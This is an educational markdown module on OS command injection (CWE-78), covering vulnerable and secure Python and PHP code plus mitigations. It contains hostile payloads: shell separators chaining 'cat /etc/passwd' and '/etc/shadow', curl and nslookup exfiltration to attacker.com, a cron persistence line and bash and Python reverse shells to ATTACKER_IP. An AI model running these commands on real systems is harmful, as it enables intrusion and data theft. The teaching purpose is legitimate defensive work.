# 04 · OS Command Injection (CWE-78)

> **Module:** `03-web-application-security/04-command-injection.md`
> **Series:** Web Application Security → Command Injection
> **CWE:** [CWE-78 – Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)

---

## Definition

**OS Command Injection** is an attack where an adversary executes arbitrary operating system commands on a server through a vulnerable application. It occurs when an application passes **unsafe, unsanitized user-supplied data** to a system shell without adequate validation.

---

## How It Works

Applications often call OS commands to perform tasks (e.g., ping a host, process a file, generate a report). When user input is embedded directly in these calls:

### Vulnerable Python Code

```python
import subprocess

# VULNERABLE — user input embedded directly in shell command
def check_host(hostname):
    result = subprocess.check_output(
        "ping -c 4 " + hostname,   # ← String concatenation = DANGER
        shell=True
    )
    return result
```

**Normal Input:** `google.com`
```bash
ping -c 4 google.com
```

**Malicious Input:** `google.com; cat /etc/passwd`
```bash
ping -c 4 google.com; cat /etc/passwd
#                    ^^^^^^^^^^^^^^^^^^ Injected command!
```

---

## Shell Command Separators (Injection Operators)

These characters allow chaining additional commands in a shell:

| Character | Shell Behaviour | Example |
|-----------|----------------|---------|
| `;` | Execute next command regardless of result | `ping host; id` |
| `&` | Run next command in background | `ping host & id` |
| `&&` | Run next command only if first SUCCEEDS | `ping host && id` |
| `\|` | Pipe output to next command | `ping host \| grep TTL` |
| `\|\|` | Run next command only if first FAILS | `invalidcmd \|\| id` |
| `` ` `` | Command substitution (backtick) | `` ping `id` `` |
| `$(...)` | Command substitution | `ping $(id)` |
| `%0a` | URL-encoded newline — starts new command | `ping%0aid` |

---

## Attack Subtypes

### Variant 1 — Argument Injection

The application runs a **fixed program** but uses user input as an **argument**. The attacker appends command separators to break out of the argument context.

```bash
# Application intent:
nslookup [user_input]

# Injected:
nslookup google.com; whoami
nslookup google.com && cat /etc/shadow
```

### Variant 2 — Command/Path Injection

The application uses user input to **select the program or path to execute** — often through environment variables.

```bash
# Vulnerable application reads APP_HOME from user input
APP_HOME=/usr/share/../../../bin/sh

# Or manipulating PATH variable
export PATH=/tmp:$PATH
# Attacker places malicious "ls" script in /tmp
ls   # ← runs attacker's script
```

---

## Blind Command Injection

When there is **no visible output** from the injected command, attackers must infer success through:

### Time Delays

```bash
# If the app pauses ~10 seconds, injection worked!
; sleep 10
| timeout 10
```

### Out-of-Band (OOB) — DNS Exfiltration

```bash
# Exfiltrate data via DNS lookup (visible on attacker's DNS server)
; nslookup `whoami`.attacker.com
; curl http://attacker.com/$(cat /etc/passwd | base64)
```

### Redirecting Output to a Web-Accessible File

```bash
; whoami > /var/www/html/output.txt
# Then visit: http://target.com/output.txt
```

---

## Common Commands Used After Exploitation

```bash
# Reconnaissance
whoami           # Current user
id               # User ID + groups
hostname         # Machine name
uname -a         # OS version + kernel
ifconfig / ip a  # Network interfaces
cat /etc/passwd  # List all users
cat /etc/shadow  # Hashed passwords (requires root)
ps aux           # Running processes
env              # Environment variables

# Persistence
crontab -e       # Cron job
echo "* * * * * /tmp/shell.sh" | crontab -

# Reverse Shell
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

---

## Impact

| Category | Description |
|----------|-------------|
| **Full System Compromise** | Attacker executes any command with the web server's privileges |
| **Data Theft** | Read any file the web server user can access |
| **Backdoor Installation** | Establish persistent reverse shell / C2 |
| **Lateral Movement** | Use the server as a pivot point into internal network |
| **Service Disruption** | `rm -rf /`, kill processes, consume resources |
| **Privilege Escalation** | Chain with a local PrivEsc exploit |

---

## Mitigation Strategies

### ✅ 1. Avoid Shell Invocation — Use Safe APIs

```python
# SECURE — Avoids shell entirely
import subprocess

def check_host(hostname):
    result = subprocess.check_output(
        ["ping", "-c", "4", hostname],  # ← List of args, NO shell=True
        # shell=False is default — no shell interpretation
    )
    return result
```

```php
// SECURE — PHP: use escapeshellarg()
$hostname = escapeshellarg($_GET['host']);
$output = shell_exec("ping -c 4 " . $hostname);

// Or even better — avoid shell_exec/system/exec entirely
// Use native PHP functions instead (e.g., fsockopen, curl)
```

### ✅ 2. Input Allowlisting (Whitelist Only)

```python
import re

def validate_hostname(hostname):
    # Only allow valid hostname characters
    if not re.match(r'^[a-zA-Z0-9\.\-]{1,253}$', hostname):
        raise ValueError("Invalid hostname")
    return hostname
```

### ✅ 3. Principle of Least Privilege

Run the web application under a **low-privilege user account** — not root or Administrator. Even if injection occurs, the damage is limited.

```bash
# Create a dedicated web app user
useradd -r -s /sbin/nologin webapp
chown -R webapp:webapp /var/www/myapp/
```

### ✅ 4. Output Encoding

Encode all output from shell commands before rendering in HTML to prevent reflected injection.

### ✅ 5. Disable Dangerous Functions (PHP)

```ini
; In php.ini — disable dangerous functions
disable_functions = exec, passthru, shell_exec, system, proc_open, popen, curl_exec
```

---

## Comparison: SQLi vs. Command Injection

| Aspect | SQL Injection | Command Injection |
|--------|---------------|-------------------|
| **Target** | Database engine | Operating system shell |
| **CWE** | CWE-89 | CWE-78 |
| **Separator** | `'`, `;`, `--`, `UNION` | `;`, `&&`, `\|`, `%0a` |
| **Impact** | Data exfiltration, DB manipulation | Full OS access, RCE |
| **Key Prevention** | Parameterized queries | Avoid shell calls, safe APIs |

---

## 🔗 External References

1. [CWE-78 – OS Command Injection (MITRE)](https://cwe.mitre.org/data/definitions/78.html)
2. [PortSwigger – OS Command Injection](https://portswigger.net/web-security/os-command-injection)
3. [OWASP – Command Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)

---

*← [03 · SQL Injection](./03-sql-injection.md) | Next Module: [Cryptography →](../04-cryptography/01-principles-of-cryptography.md)*

## Related Notes & Lab Applications
* [Operating Systems](../01-fundamentals/02-operating-systems.md)
* [OWASP Top 10](02-owasp-top-10.md)
* [DVWA Setup](../06-tools-and-labs/02-dvwa-setup.md)
* [Start Here](../START%20HERE.md)
